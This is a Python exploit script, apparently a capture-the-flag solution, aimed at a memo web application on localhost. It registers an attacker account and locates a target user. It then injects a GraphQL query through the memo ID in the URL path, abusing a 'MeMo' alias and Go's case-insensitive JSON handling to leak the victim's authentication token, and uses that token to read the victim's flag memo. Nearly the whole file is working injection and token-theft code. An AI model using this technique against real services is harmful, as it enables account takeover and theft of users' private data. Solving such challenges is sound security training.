
import requests
import json
import urllib.parse
import sys

BASE_URL = "http://localhost:8081"

def register_attacker():
    url = f"{BASE_URL}/api/register"
    data = {"username": "attacker", "password": "password"}
    try:
        r = requests.post(url, json=data)
        if r.status_code != 200:
            if "already exists" in r.text:
                return login_attacker()
            print(f"Error registering: {r.status_code} {r.text}")
            return None
        return r.json()
    except Exception as e:
        print(f"Error authenticating: {e}")
        return None

def login_attacker():
    url = f"{BASE_URL}/api/login"
    data = {"username": "attacker", "password": "password"}
    try:
        r = requests.post(url, json=data)
        if r.status_code != 200:
            print(f"Error logging in: {r.status_code} {r.text}")
            return None
        return r.json()
    except Exception as e:
        print(f"Error logging in: {e}")
        return None

def get_target_info(attacker_token):
    # Get all memos to find one from "mask" user
    # Return (mask_user_id, valid_memo_id)
    headers = {"Authorization": f"Bearer {attacker_token}"}
    try:
        r = requests.get(f"{BASE_URL}/api/memos", headers=headers)
        r.raise_for_status()
        memos = r.json()
        for memo in memos:
            if memo.get('user') and memo['user']['username'] == 'mask':
                return memo['user']['id'], memo['id']
    except Exception as e:
        print(f"Error getting memos: {e}")
        return None, None
    return None, None

def leak_token(mask_user_id, valid_memo_id):
    # Exploit with MeMo alias to bypass conflict and leverage Go JSON case-insensitivity
    # WE MUST USE VALID MEMO ID for the first query to avoid "memo not found" error.
    
    # Payload: 
    # memo(id: "VALID_ID") { id } MeMo: user(id: "MASK_ID") { content: token } } #
    
    payload_raw = f'{valid_memo_id}") {{ id }} MeMo: user(id: "{mask_user_id}") {{ content: token }} }} #'
    encoded_payload = urllib.parse.quote(payload_raw)
    url = f"{BASE_URL}/api/memo/{encoded_payload}"
    
    try:
        r = requests.get(url)
        if r.status_code != 200:
            print(f"Failed to leak token. Status: {r.status_code}, Body: {r.text}")
            return None
            
        data = r.json()
        print(f"Debug: Leaked data: {data}")
        return data.get('content')
        
    except Exception as e:
        print(f"Error exploiting: {e}")
        return None

def get_flag(token):
    headers = {
        "Authorization": f"Bearer {token}"
    }
    try:
        r = requests.get(f"{BASE_URL}/api/memos", headers=headers)
        r.raise_for_status()
        memos = r.json()
        for memo in memos:
            if "FLAG" in memo['content']:
                return memo['content']
    except Exception as e:
        print(f"Error getting flag: {e}")
        return None
    return None

def main():
    print("[*] Registering attacker...")
    attacker = register_attacker()
    if not attacker:
        print("[-] Could not create attacker user.")
        return
    attacker_token = attacker['token']
    print(f"[+] Attacker token: {attacker_token}")

    print("[*] Finding mask user ID and valid memo ID...")
    mask_user_id, valid_memo_id = get_target_info(attacker_token)
    if not mask_user_id:
        print("[-] Could not find mask user ID or memo.")
        return
    print(f"[+] Found mask user ID: {mask_user_id}")
    print(f"[+] Found valid memo ID: {valid_memo_id}")
    
    print("[*] Leaking token using MeMo alias...")
    token = leak_token(mask_user_id, valid_memo_id)
    if not token:
        print("[-] Could not leak token.")
        return
    print(f"[+] Leaked token: {token}")
    
    print("[*] Retrieving flag...")
    flag = get_flag(token)
    if not flag:
        print("[-] Could not find flag.")
        return
    
    print(f"\n[SUCCESS] FLAG: {flag}")

if __name__ == "__main__":
    main()
